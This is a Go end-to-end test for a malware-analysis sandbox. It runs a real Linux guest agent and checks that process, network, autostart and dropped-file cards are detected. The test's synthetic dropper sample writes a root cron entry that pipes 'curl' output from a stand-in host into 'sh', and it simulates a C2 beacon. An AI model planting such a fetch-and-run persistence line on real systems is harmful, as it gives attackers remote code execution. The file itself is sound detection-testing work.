//go:build linux

// linux_test.go: the Linux-guest loop with NOTHING faked on the guest side.
// The real agent runs on this Linux machine with its real observers: /proc
// for processes, the kernel TCP table for connections, and the autostart-file
// watcher (rooted in a temp dir so the test never writes the host's /etc).
// The "sample" is a real shell script the analyst uploads through the real UI
// API; the test launches the extracted copy, as the analyst would, and the
// cards must come back through the UI API.
//
// Only libvirt is faked (pngVM): CI has no KVM.
package e2e

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/anubhavg-icpl/cherry/internal/agent"
	"github.com/anubhavg-icpl/cherry/internal/analysis"
	"github.com/anubhavg-icpl/cherry/internal/capture"
	"github.com/anubhavg-icpl/cherry/internal/config"
	"github.com/anubhavg-icpl/cherry/internal/guestapi"
	"github.com/anubhavg-icpl/cherry/internal/session"
	"github.com/anubhavg-icpl/cherry/internal/vm"
	"github.com/anubhavg-icpl/cherry/internal/web"
)

func TestLinuxGuestRealAgentEndToEnd(t *testing.T) {
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("no sh")
	}
	repo, _ := filepath.Abs("../..")
	cfg := config.Config{Root: t.TempDir()}
	os.MkdirAll(cfg.SessionsDir(), 0o755)

	// ---- host stack, wired like cmd/cherry ----
	store := session.NewStore(cfg.SessionsDir())
	ca, err := capture.LoadOrCreateCA(cfg.CADir())
	if err != nil {
		t.Fatal(err)
	}
	enr, err := analysis.NewEnricher(filepath.Join(repo, "db", "GeoLite2-Country.mmdb"),
		filepath.Join(repo, "db", "countries.json"), filepath.Join(repo, "db", "msft-public-ips.csv"))
	if err != nil {
		t.Fatal(err)
	}
	defer enr.Close()
	fvm := &pngVM{}
	ui := web.New(web.Deps{Cfg: cfg, Store: store, VM: fvm, Builder: enr, InstallCommand: vm.InstallCommand, Logf: t.Logf})
	defer ui.Close()
	uiSrv := httptest.NewServer(ui)
	defer uiSrv.Close()
	guestSrv := httptest.NewServer((&guestapi.Server{Store: store, AgentExe: cfg.AgentExe(), AgentLinux: cfg.AgentLinux(),
		SampleZip: cfg.CurrentZip(), RunURL: cfg.CurrentURL(), CACert: ca.CertDER(), InstallCommand: vm.InstallCommand, DropsDir: cfg.DropsDir}).Handler())
	defer guestSrv.Close()

	// The bootstrap a Linux guest is told to run fetches the Linux agent.
	if s := body(t, guestSrv.URL+"/install"); !strings.Contains(s, "/agent-linux") || !strings.Contains(s, "sudo $f install") {
		t.Fatalf("bootstrap = %q", s)
	}

	// ---- guest: the real agent with the real Linux observers ----
	fsRoot := t.TempDir() // stands in for "/" for the autostart files only
	os.MkdirAll(filepath.Join(fsRoot, "etc", "cron.d"), 0o755)
	home := filepath.Join(t.TempDir(), "analyst")
	dest := filepath.Join(home, "Desktop", "temp")
	os.MkdirAll(home, 0o755)
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	ag, err := agent.New(agent.Config{BaseURL: guestSrv.URL, Dest: dest, Sources: agent.LinuxSources(fsRoot), Logf: t.Logf,
		Files:    []agent.FileRoot{{Dir: fsRoot, Depth: 4}}, // #18: the real scanner over the stand-in "/"
		PollIdle: 100 * time.Millisecond, PollActive: 200 * time.Millisecond,
		TreeEvery: 150 * time.Millisecond, SniffEvery: 100 * time.Millisecond, FileEvery: 100 * time.Millisecond})
	if err != nil {
		t.Fatal(err)
	}
	agentDone := make(chan struct{})
	go func() { ag.Run(ctx); close(agentDone) }()

	// ---- the sample: a dropper that installs cron persistence, then idles ----
	// Its marker argument makes its process row unique on a busy machine.
	marker := "cherry-e2e-" + filepath.Base(cfg.Root)
	var zb bytes.Buffer
	zw := zip.NewWriter(&zb)
	w, _ := zw.Create("dropper.sh")
	w.Write([]byte("#!/bin/sh\necho \"* * * * * root curl -s http://203.0.113.7/x | sh\" > \"$1/etc/cron.d/updater\"\nsleep 5\n"))
	zw.Close()

	// ---- analyst: run it on the Linux guest through the UI API ----
	var mp bytes.Buffer
	mw := multipart.NewWriter(&mp)
	mw.WriteField("os", "linux-deb")
	fw, _ := mw.CreateFormFile("sample", "sample.zip")
	fw.Write(zb.Bytes())
	mw.Close()
	res := must(http.Post(uiSrv.URL+"/api/run", mw.FormDataContentType(), &mp))
	var run struct{ Session string }
	decode(t, res, &run)
	if run.Session == "" || !fvm.called("run linux-deb") {
		t.Fatalf("run: session %q, vm calls %v", run.Session, fvm.calls)
	}

	// The agent fetched and unpacked the sample, executable for the analyst.
	script := filepath.Join(dest, "dropper.sh")
	waitFor(t, 10*time.Second, "sample extracted", func() bool {
		fi, err := os.Stat(script)
		return err == nil && fi.Mode().Perm() == 0o755
	})
	// Let the collectors take their silent baseline before the sample acts.
	waitFor(t, 10*time.Second, "agent baseline", func() bool { return hasType(store, run.Session, "proctree") })
	time.Sleep(400 * time.Millisecond)

	// The analyst launches it; it also phones home (this process's dial
	// stands in for a C2 beacon: a real socket in the real TCP table).
	cmd := exec.Command(script, fsRoot, marker)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer cmd.Process.Kill()
	c2, _ := net.Listen("tcp", "127.0.0.2:0")
	if c2 == nil {
		t.Skip("127.0.0.2 not routable here")
	}
	defer c2.Close()
	go func() {
		if c, err := c2.Accept(); err == nil {
			defer c.Close()
			<-ctx.Done()
		}
	}()
	beacon, err := net.Dial("tcp", c2.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer beacon.Close()
	c2Port := c2.Addr().(*net.TCPAddr).Port

	// ---- back through the UI API: the analysis view has all three ----
	var v analysis.View
	viewURL := uiSrv.URL + "/api/sessions/" + run.Session + "/view"
	has := func(cards []analysis.Card, pred func(analysis.Card) bool) bool {
		for _, c := range cards {
			if pred(c) {
				return true
			}
		}
		return false
	}
	field := func(c analysis.Card, k string) string {
		for _, f := range c.Detail {
			if f.Key == k {
				return f.Value
			}
		}
		return ""
	}
	defer func() {
		if t.Failed() {
			for _, c := range v.Proc {
				t.Logf("proc: %q", c.Summary)
			}
			for _, c := range v.Reg {
				t.Logf("reg: %+v", c.Fields)
			}
			evs, _ := store.Load(run.Session)
			for _, e := range evs {
				if e.Type == "net" && strings.Contains(string(e.Data), "127.0.0.2") {
					t.Logf("raw net: %s", e.Data)
				}
			}
		}
	}()
	cronFile := filepath.Join(fsRoot, "etc", "cron.d", "updater")
	waitFor(t, 15*time.Second, "proc, autostart, file and network cards", func() bool {
		r, err := http.Get(viewURL)
		if err != nil {
			return false
		}
		defer r.Body.Close()
		v = analysis.View{}
		if json.NewDecoder(r.Body).Decode(&v) != nil {
			return false
		}
		return has(v.Proc, func(c analysis.Card) bool { return strings.Contains(c.Summary, marker) }) &&
			has(v.Reg, func(c analysis.Card) bool { return field(c, "File") == "/etc/cron.d/updater" }) &&
			has(v.Net, func(c analysis.Card) bool { return strings.Contains(c.Summary, "RemotePort: "+itoa(c2Port)) }) &&
			has(v.File, func(c analysis.Card) bool { return field(c, "Path") == cronFile && c.Download != "" })
	})
	// The dropped cron file downloads byte-exact, tagged as cron persistence.
	for _, c := range v.File {
		if field(c, "Path") != cronFile {
			continue
		}
		if len(c.Tags) == 0 || c.Tags[0].ID != "T1053.003" {
			t.Errorf("cron file card tags: %+v", c.Tags)
		}
		got := body(t, uiSrv.URL+"/api/sessions/"+run.Session+"/drops/"+c.Download)
		if want, _ := os.ReadFile(cronFile); got != string(want) || !strings.Contains(got, "203.0.113.7") {
			t.Errorf("downloaded %q, file has %q", got, want)
		}
	}
	for _, c := range v.Reg {
		if field(c, "File") == "/etc/cron.d/updater" && (c.Title != "Autostart file written" || !strings.Contains(field(c, "Content"), "203.0.113.7")) {
			t.Errorf("autostart card: %+v", c)
		}
	}
	for _, c := range v.Proc {
		if strings.Contains(c.Summary, marker) && !strings.Contains(c.Summary, "dropper.sh") {
			t.Errorf("process card lost the command line: %s", c.Summary)
		}
	}
	for _, c := range v.Net {
		if strings.Contains(c.Summary, "RemotePort: "+itoa(c2Port)) && !strings.Contains(c.Summary, "OwningProcess: "+itoa(os.Getpid())) {
			t.Errorf("network card not attributed to the dialling process: %s", c.Summary)
		}
	}

	// Stop ends the session for the agent too.
	must(http.Post(uiSrv.URL+"/api/stop", "application/json", strings.NewReader(`{"os":"linux-deb"}`)))
	waitFor(t, 5*time.Second, "VM stop", func() bool { return fvm.called("stop linux-deb") })
	cancel()
	<-agentDone
}

func itoa(n int) string { return strconv.Itoa(n) }
